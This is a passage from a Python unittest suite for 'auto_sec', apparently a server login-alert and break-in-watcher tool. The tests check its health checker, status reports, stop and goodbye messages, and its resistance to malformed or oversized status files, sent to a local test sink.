        self.assertEqual(len(self.sink.messages()), 2)        # an hour later: again
        self.states("auto-sec-alert.service inactive\nauto-sec-login-watch.service failed\n")
        self.run_cmd("check")
        self.assertEqual(len(self.sink.messages()), 3)        # something more broke: at once
        self.assertIn("the journal reader is not running", self.sink.messages()[2]["text"])
        self.states("")
        self.run_cmd("check")
        self.assertEqual(len(self.sink.messages()), 4)
        self.assertIn("auto_sec detection is working again on lab-host", self.sink.messages()[3]["text"])
        self.run_cmd("check")
        self.assertEqual(len(self.sink.messages()), 4)

    def test_quiet_while_an_auto_sec_run_works_on_detection(self):
        # An install starts the units before the PAM line is in place. On a slow connection the
        # checker's first run falls into that gap: it must not call it a problem.
        self.beats()
        os.remove(os.path.join(self.lab.root, "usr/share/pam-configs/auto-sec-login-alert"))
        with open(os.path.join(self.lab.root, "etc/pam.d/common-session"), "w") as fh:
            fh.write("session\trequired\tpam_unix.so \n# end of pam-auth-update config\n")
        marker = os.path.join(self.lab.root, "run/auto-sec/detect-planned")
        open(marker, "w").close()
        r = self.run_cmd("check")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("an auto_sec run is working on detection", r.stderr)
        self.assertEqual(self.sink.messages(), [])
        path = os.path.join(self.lab.state_dir, "check.json")
        self.assertGreater(load(path)["last_run"], time.time() - 60)     # the services see that it still runs
        # the run is done and the PAM line is in place: nothing was ever said, nothing is said now
        self.lab.pam_ok()
        os.utime(marker, (time.time() - 1000, time.time() - 1000))
        self.run_cmd("check")
        self.assertEqual(self.sink.messages(), [])
        # without a run going on, the same gap IS a problem
        os.remove(os.path.join(self.lab.root, "usr/share/pam-configs/auto-sec-login-alert"))
        self.run_cmd("check")
        self.assertEqual(len(self.sink.messages()), 1)
        self.assertIn("the PAM profile /usr/share/pam-configs/auto-sec-login-alert is missing or was changed",
                      self.sink.messages()[0]["text"])

    def test_each_thing_it_asks(self):
        def problems():
            self.run_cmd("check")
            return " | ".join(load(os.path.join(self.lab.state_dir, "check.json"))["problems"])
        self.beats()
        self.assertEqual(problems(), "")
        self.beats(age=300)
        p = problems()
        self.assertIn("the sender has not answered since", p)
        self.assertIn("the journal reader has not answered since", p)
        self.beats()
        os.unlink(os.path.join(self.lab.root, "etc/pam.d/common-session"))
        self.assertIn("the login hook's line is no longer in /etc/pam.d/common-session", problems())
        self.lab.pam_ok()
        with open(os.path.join(self.lab.root, "usr/share/pam-configs/auto-sec-login-alert"), "w") as fh:
            fh.write("Name: somebody else\n")
        self.assertIn("the PAM profile /usr/share/pam-configs/auto-sec-login-alert is missing or was changed", problems())
        self.lab.pam_ok()
        os.unlink(os.path.join(self.lab.root, "usr/local/sbin/auto-sec-login-hook"))
        self.assertIn("the login hook /usr/local/sbin/auto-sec-login-hook is missing", problems())
        self.lab.pam_ok()
        ev = self.lab.hook("sshd", "root", "1")
        os.utime(ev, (time.time() - 600, time.time() - 600))
        self.assertIn("the queue is not moving: 1 event(s) wait", problems())
        os.unlink(ev)
        for unit, words in (("auto-sec-alert.path", "the sender's wake-up is not running"),
                            ("auto-sec-alive.timer", "the daily message's timer is not running")):
            self.states(unit + " inactive\n")
            self.assertIn(words, problems())
        self.states("")
        mod.write_json(os.path.join(self.lab.state_dir, "state.json"), {"fail_since": time.time() - 1200, "fail_why": "URLError"})
        self.assertIn("messages cannot be sent since", problems())
        mod.write_json(os.path.join(self.lab.state_dir, "state.json"), {"installed": time.time() - 3 * 86400, "last_alive": time.time() - 2 * 86400})
        due = mod.alive_due(mod.load_conf(), time.time())
        if time.time() - due > 1800:
            self.assertIn("the daily message of", problems())
        mod.write_json(os.path.join(self.lab.state_dir, "state.json"), {"installed": time.time() - 3 * 86400, "last_alive": time.time()})
        self.assertEqual(problems(), "")

    def test_journal_only_mode_does_not_ask_about_pam(self):
        self.lab.write_conf("auditor", QUIET_FP, "false", self.sink.api)
        self.beats()
        os.unlink(os.path.join(self.lab.root, "etc/pam.d/common-session"))
        os.unlink(os.path.join(self.lab.root, "usr/local/sbin/auto-sec-login-hook"))
        self.run_cmd("check")
        self.assertEqual(self.sink.messages(), [])

    def test_a_boot_is_said_once(self):
        self.beats()
        self.run_cmd("check")
        with open(os.path.join(self.lab.root, "proc/sys/kernel/random/boot_id"), "w") as fh:
            fh.write("99999999-2222-3333-4444-555555555555\n")
        self.run_cmd("check")
        self.run_cmd("check")
        msgs = self.sink.messages()
        self.assertEqual(len(msgs), 1)
        self.assertIn("lab-host started again (a boot)", msgs[0]["text"])

    def test_no_telegram_no_message_and_it_tries_again(self):
        self.beats()
        self.states("auto-sec-alert.service inactive\n")
        self.sink.mode("500 50")
        r = self.run_cmd("check")
        # not a failure of the checker's unit (that would send "the watcher was stopped"): it says so and tries again
        self.assertEqual(r.returncode, 0)
        self.assertIn("could not send the problem message (HTTP 500)", r.stderr)
        self.assertIn("problem: the sender is not running", r.stderr)
        self.assertEqual(self.sink.messages(), [])
        self.sink.mode("ok")
        self.run_cmd("check")
        self.assertEqual(len(self.sink.messages()), 1)

    def test_stopped_message(self):
        r = self.run_cmd("stopped", "auto-sec-login-watch.service", "exit-code")
        self.assertEqual(r.returncode, 0, r.stderr)
        msgs = self.sink.messages()
        self.assertEqual(len(msgs), 1)
        self.assertIn("auto_sec: the watcher on lab-host was stopped.", msgs[0]["text"])
        self.assertIn("Unit: auto-sec-login-watch.service (exit-code)", msgs[0]["text"])
        self.assertIn("After a crash it starts again by itself", msgs[0]["text"])        # a service restarts
        self.run_cmd("stopped", "auto-sec-login-watch.service", "exit-code")
        self.assertEqual(len(self.sink.messages()), 1)        # a unit that keeps failing: not a flood
        self.run_cmd("stopped", "auto-sec-alert.path")
        self.assertEqual(len(self.sink.messages()), 2)
        self.assertNotIn("starts again by itself", self.sink.messages()[1]["text"])       # a path unit does not
        self.assertIn("The checker says more within 5 minutes.", self.sink.messages()[1]["text"])

    def test_odd_state_files_stop_neither_the_checker_nor_the_status_nor_the_stop_message(self):
        for name, body in (("state.json", '{"unsent": 5, "alerts": {"a": 1}, "day": [], "last_alive": "x", "notices": 7}'),
                           ("check.json", '{"since": "x", "said": "y", "boot": 5, "codes": "z", "problems": 3}'),
                           ("stopped.json", '{"auto-sec-alert.service": "x", "other": []}')):
            with open(os.path.join(self.lab.state_dir, name), "w", encoding="utf-8") as fh:
                fh.write(body)
        r = self.run_cmd("check")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
        r = self.run_cmd("status")
        self.assertEqual((r.returncode in (0, 3), "Traceback" in r.stderr), (True, False), r.stderr)
        r = self.run_cmd("status", "--json")
        self.assertIn(json.loads(r.stdout)["verdict"], ("on", "dead"))
        before = len(self.sink.messages())
        r = self.run_cmd("stopped", "auto-sec-alert.service")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
        self.assertEqual(len(self.sink.messages()), before + 1)         # and the stop message still goes out

    def test_stopped_by_an_auto_sec_run_or_a_shutdown_is_silent(self):
        marker = os.path.join(self.lab.root, "run/auto-sec/detect-planned")
        open(marker, "w").close()
        self.run_cmd("stopped", "auto-sec-alert.service")
        self.assertEqual(self.sink.messages(), [])
        os.utime(marker, (time.time() - 1000, time.time() - 1000))      # an old marker does not count
        self.run_cmd("stopped", "auto-sec-alert.service")
        self.assertEqual(len(self.sink.messages()), 1)
        os.unlink(marker)
        with open(os.path.join(self.lab.root, "stub/system"), "w") as fh:
            fh.write("stopping\n")
        self.run_cmd("stopped", "auto-sec-check.timer")
        self.assertEqual(len(self.sink.messages()), 1)

    def test_status(self):
        self.beats()
        mod.write_json(os.path.join(self.lab.state_dir, "state.json"), {"last_alive": 1795000000, "installed": time.time()})
        r = self.run_cmd("status", "--json")
        out = json.loads(r.stdout)
        self.assertEqual(out["verdict"], "on")
        self.assertEqual(out["line"], "detection: on, last alive message " + utc(1795000000))
        self.assertTrue(out["test_mode"])
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0)
        self.assertIn("TEST MODE: messages go to http://127.0.0.1:", r.stdout)
        self.states("auto-sec-alert.service inactive\n")
        beat = os.path.join(self.lab.state_dir, "sender.alive")
        os.utime(beat, (1795003600, 1795003600))
        r = self.run_cmd("status", "--json")
        out = json.loads(r.stdout)
        self.assertEqual(out["verdict"], "dead")
        self.assertEqual(out["since"], 1795003600)
        self.assertTrue(out["line"].startswith("detection: DEAD since %s (the sender is not running" % utc(1795003600)), out["line"])
        self.assertEqual(self.run_cmd("status").returncode, 3)
        # a problem that does not stop alerts: still on, and said
        self.states("auto-sec-alive.timer inactive\n")
        self.beats()
        out = json.loads(self.run_cmd("status", "--json").stdout)
        self.assertEqual(out["verdict"], "on")
        self.assertIn("1 problem(s)", out["line"])


class TestWatched(WithSink):
    """The checker, the status and the stop message with break-in alerts on: they ask about the break-in watcher too."""
    lab_args = {"breakin": "true"}

    def watcher(self, age=0, **what):
        return self.lab.watcher(int(time.time()) - age, **what)

    def check(self):
        r = self.run_cmd("check")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
        return load(os.path.join(self.lab.state_dir, "check.json"))

    def status(self):
        r = self.run_cmd("status", "--json")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
        return json.loads(r.stdout)

    def test_all_is_well(self):
        self.beats()
        self.watcher(status=WATCH_OK)
        self.assertEqual((self.check()["problems"], self.sink.messages()), ([], []))
        out = self.status()
        self.assertEqual((out["verdict"], out["problems"], out["breakin_verdict"]), ("on", [], "on"))
        self.assertEqual(out["breakin_line"], "learning until 2026-12-06 09:12 UTC (213 programs of 41 services known)")
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0)
        self.assertIn("\nbreakin-watch: active\n", r.stdout)
        self.assertIn("\nbreak-in:      learning until 2026-12-06 09:12 UTC (213 programs of 41 services known)\n", r.stdout)

    def test_the_watcher_down_is_a_problem_and_login_alerts_stay_on(self):
        self.beats()
        self.watcher(status=WATCH_OK)
        self.states("auto-sec-breakin-watch.service failed\n")
        self.assertEqual(self.check()["codes"], ["unit:auto-sec-breakin-watch.service"])
        msgs = self.sink.messages()
        self.assertEqual(len(msgs), 1)
        self.assertIn("auto_sec detection problem: lab-host\n"
                      "- the break-in watcher is not running (auto-sec-breakin-watch.service: failed)\n", msgs[0]["text"])
        self.check()
        self.assertEqual(len(self.sink.messages()), 1)          # five minutes later: not again
        out = self.status()
        self.assertEqual((out["verdict"], out["breakin_verdict"]), ("on", "dead"))        # login alerts work without it
        self.assertTrue(out["line"].startswith("detection: on, last alive message "), out["line"])
        self.assertIn("(1 problem(s): the break-in watcher is not running (auto-sec-breakin-watch.service: failed))", out["line"])
        self.assertRegex(out["breakin_line"], r"^DEAD since 20[0-9-]+ [0-9:]+ UTC \(the break-in watcher is not running ")
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0)                       # not 3: that says login alerts are dead
        self.assertIn("\nbreakin-watch: failed\n", r.stdout)
        self.assertIn("\nbreak-in:      DEAD since ", r.stdout)
        self.assertIn("\nproblem:       the break-in watcher is not running", r.stdout)
        self.states("")
        self.check()
        self.assertEqual(len(self.sink.messages()), 2)
        self.assertIn("auto_sec detection is working again on lab-host", self.sink.messages()[1]["text"])

    def test_a_watcher_that_stopped_answering(self):
        self.beats()
        d = self.watcher(age=300, status=WATCH_OK)              # its unit is "active", its heartbeat is 5 minutes old
        when = utc(os.stat(os.path.join(d, "watch.alive")).st_mtime)
        rec = self.check()
        self.assertEqual((rec["codes"], rec["problems"]), (["beat:breakin"], ["the break-in watcher has not answered since " + when]))
        out = self.status()
        self.assertEqual((out["verdict"], out["breakin_verdict"]), ("on", "dead"))
        self.assertEqual(out["breakin_line"], "DEAD since %s (the break-in watcher has not answered since %s)" % (when, when))
        os.unlink(os.path.join(d, "watch.alive"))               # it never answered
        self.assertEqual(self.check()["problems"], ["the break-in watcher has not answered since it was installed"])
        self.assertEqual(self.status()["breakin_line"],
                         "DEAD since it was installed (the break-in watcher has not answered since it was installed)")

    def test_what_the_watcher_says_is_wrong_with_itself(self):
        self.beats()
        self.watcher(status={"line": "break-in alerts: on since 2026-12-06 (430 programs of 44 services known)",
                             "problems": ["3 file systems cannot be watched: /mnt/a", 7, None, {"x": 1}, "",
                                          "the kernel lost events\n\x1b[31m 2 times", "P" * 500, "four", "five", "six", "seven"]})
        rec = self.check()
        self.assertEqual(rec["codes"], ["breakin:%d" % i for i in range(5)])        # at most 5, cleaned
        self.assertEqual(rec["problems"], ["the break-in watcher says: " + x for x in (
            "3 file systems cannot be watched: /mnt/a", "the kernel lost events??[31m 2 times", "P" * 160, "four", "five")])
        text = self.sink.messages()[0]["text"]
        self.assertIn("\n- the break-in watcher says: 3 file systems cannot be watched: /mnt/a\n", text)
        self.assertTrue(all(32 <= ord(c) < 127 or c == "\n" for c in text), text)
        out = self.status()
        self.assertEqual((out["verdict"], out["breakin_verdict"]), ("on", "on"))          # it runs
        self.assertEqual(out["breakin_line"], "on since 2026-12-06 (430 programs of 44 services known) "
                                              "(5 problem(s): 3 file systems cannot be watched: /mnt/a)")

    def test_a_broken_huge_or_hostile_status_file_stops_nothing(self):
        self.beats()
        path = os.path.join(self.watcher(), "status.json")
        bodies = {"not JSON": b"{ this is not JSON", "empty": b"", "a list": b"[1, 2]", "a word": b'"line"', "a number": b"1e999",
                  "not text": b"\xff\xfe\x00\x01" * 100,
                  "huge": b'{"line": "' + b"A" * 2000000 + b'"}',
                  "deep": b'{"problems": ' + b"[" * 100000 + b"]" * 100000 + b"}"}
        for name, body in bodies.items():
            with open(path, "wb") as fh:
                fh.write(body)
            self.assertEqual(mod.breakin_said(), ("", [], False), name)
        cannot = "the break-in watcher's status cannot be read (/var/lib/auto-sec/breakin/status.json)"
        rec = self.check()                                      # the deep one is still there
        self.assertEqual((rec["codes"], rec["problems"]), (["breakin:status"], [cannot]))
        os.unlink(path)
        os.mkdir(path)                                          # a folder
        self.assertEqual(mod.breakin_said(), ("", [], False))
        os.rmdir(path)
        os.symlink("/dev/zero", path)                           # a link to a file without an end
        self.assertEqual(mod.breakin_said(), ("", [], False))
        os.unlink(path)
        os.mkfifo(path)                                         # a pipe nobody writes to: reading it would wait for ever

        def waited(_signum, _frame):
            raise AssertionError("the pipe was opened: the program waits for it")
        before = signal.signal(signal.SIGALRM, waited)
        signal.alarm(20)
        try:
            self.assertEqual(mod.breakin_said(), ("", [], False))
        finally:
            signal.alarm(0)
            signal.signal(signal.SIGALRM, before)
        self.assertEqual(self.check()["problems"], [cannot])
        out = self.status()
        self.assertEqual((out["verdict"], out["breakin_verdict"], out["breakin_line"]),
                         ("on", "on", "running, but its status cannot be read"))
        os.unlink(path)
        # a file that can be read, with values of the wrong kind: none of them is used
        for body in ({"line": 5, "problems": "none"}, {"line": ["x"], "problems": {"a": 1}},
                     {"line": None, "problems": [[1], {"a": 2}, 3.5, True, None]}, {}):
            self.watcher(status=body)
            self.assertEqual(mod.breakin_said(), ("", [], True), body)
        self.assertEqual(self.check()["problems"], [])
        self.assertEqual(self.status()["breakin_line"], "running")
        # its line is cut and cleaned like every other value
        self.watcher(status={"line": "break-in alerts: " + "L" * 500 + "\n\x1b[2J", "problems": []})
        self.assertEqual(self.status()["breakin_line"], "L" * 183)

    def test_the_stop_message_for_the_break_in_watcher(self):
        r = self.run_cmd("stopped", "auto-sec-breakin-watch.service", "exit-code")
        self.assertEqual(r.returncode, 0, r.stderr)
        msgs = self.sink.messages()
        self.assertEqual(len(msgs), 1)
        self.assertIn("auto_sec: the watcher on lab-host was stopped.\nUnit: auto-sec-breakin-watch.service (exit-code)\n", msgs[0]["text"])
        # a service: it restarts by itself, and the checker asks about it
        self.assertIn("After a crash it starts again by itself; if it stays down, the checker says so within 5 minutes.", msgs[0]["text"])
        self.run_cmd("stopped", "auto-sec-breakin-watch.service", "exit-code")
        self.assertEqual(len(self.sink.messages()), 1)          # a watcher that keeps failing: not a flood

    def test_odd_values_in_the_new_fields_stop_neither_the_checker_nor_the_status(self):
        self.beats()
        self.watcher(status=WATCH_OK)
        with open(os.path.join(self.lab.state_dir, "state.json"), "w", encoding="utf-8") as fh:
            fh.write(ODD_STATE)
        self.assertEqual((self.check()["problems"], self.sink.messages()), ([], []))
        out = self.status()
        self.assertEqual((out["verdict"], out["waiting"], out["unsent"], out["day"]["breakin"], out["last_alive"]), ("on", 3, 2, 0, 0))
        r = self.run_cmd("status")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
        self.assertIn("3 message(s) waiting, 2 not sent", r.stdout)


class TestUnwatched(WithSink):
    """The same commands with the settings of 0.7 (no `breakin = true`): nothing asks about a break-in watcher."""

    def test_the_checker_and_the_status_do_not_ask_about_the_watcher(self):
        self.beats()
        self.states("auto-sec-breakin-watch.service inactive\n")        # not running, no heartbeat, not even its folder
        r = self.run_cmd("check")
        self.assertEqual((r.returncode, self.sink.messages()), (0, []), r.stderr)
        self.assertEqual(load(os.path.join(self.lab.state_dir, "check.json"))["problems"], [])
        out = json.loads(self.run_cmd("status", "--json").stdout)
        self.assertEqual((out["verdict"], out["problems"], out["breakin_verdict"], out["breakin_line"]), ("on", [], "off", ""))
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0)
        self.assertNotIn("break", r.stdout)


class TestGoodbye(WithSink):
    """The last message of a removal: of everything (goodbye), or of the break-in alerts alone (goodbye-breakin)."""
    WHEN = r"at 20[0-9]{2}-[0-9]{2}-[0-9]{2} [0-9:]{8} UTC \([0-9:]{8} \S+ server time\)\."

    def test_the_last_message_of_each_removal(self):
        r = self.run_cmd("goodbye")
        self.assertEqual((r.returncode, r.stdout), (0, ""), r.stderr)
        r2 = self.run_cmd("goodbye-breakin")
        self.assertEqual((r2.returncode, r2.stdout), (0, ""), r2.stderr)
        msgs = [m["text"] for m in self.sink.messages()]
        self.assertEqual(len(msgs), 2)
        # the removal of everything: the words of 0.7
        self.assertRegex(msgs[0], r"^auto_sec: login alerts are being taken out of lab-host by an auto_sec run "
                                  r"\(-e detection_remove=true\), " + self.WHEN + r"\nNo more messages will come from this server\. "
                                  r"If this was not you, look at the server now\.$")
        # the removal of the break-in alerts alone
        self.assertRegex(msgs[1], r"^auto_sec: break-in alerts are being taken out of lab-host by an auto_sec run "
                                  r"\(-e detection_breakin_remove=true\), " + self.WHEN + r"\nLogin alerts stay\. "
                                  r"If this was not you, look at the server now\.$")
        self.assertNotIn(TOKEN, r.stdout + r.stderr + r2.stdout + r2.stderr + "".join(msgs))
        self.assertIn("\n  goodbye-breakin ", self.run_cmd("--help").stdout)      # and the help knows the new command

    def test_a_last_message_that_cannot_be_sent(self):
        self.sink.mode("500 50")
        for cmd in ("goodbye", "goodbye-breakin"):
            r = self.run_cmd(cmd)
            self.assertEqual((r.returncode, "Traceback" in r.stderr), (1, False), r.stderr)       # the run sees it, and says so
            self.assertNotIn(TOKEN, r.stdout + r.stderr)
        self.assertEqual(self.sink.messages(), [])
        self.sink.mode("ok")
        self.assertEqual(self.run_cmd("goodbye-breakin").returncode, 0)
        self.assertEqual(len(self.sink.messages()), 1)
        os.unlink(os.path.join(self.lab.root, "etc/auto-sec/detect.conf"))                         # no settings: like every command
        self.assertEqual(self.run_cmd("goodbye-breakin").returncode, 2)


class Lines(unittest.TextTestResult):
    """One PASS or FAIL line per test, like the other suites."""

    @staticmethod
    def _name(test):
        cls, meth = test.id().split(".")[-2:]
        return "%-9s %s" % (cls[4:].lower(), test.shortDescription() or meth[5:].replace("_", " "))

    def addSuccess(self, test):
        super().addSuccess(test)
        print("PASS  " + self._name(test), flush=True)

    def addFailure(self, test, err):
        super().addFailure(test, err)
        print("FAIL  " + self._name(test), flush=True)

    def addError(self, test, err):
        super().addError(test, err)
        print("FAIL  %s (error)" % self._name(test), flush=True)

    def addSkip(self, test, reason):
        super().addSkip(test, reason)
        print("INFO  %s: not run here: %s" % (self._name(test), reason), flush=True)


if __name__ == "__main__":
    unittest.main(testRunner=unittest.TextTestRunner(resultclass=Lines, verbosity=0, stream=sys.stderr))
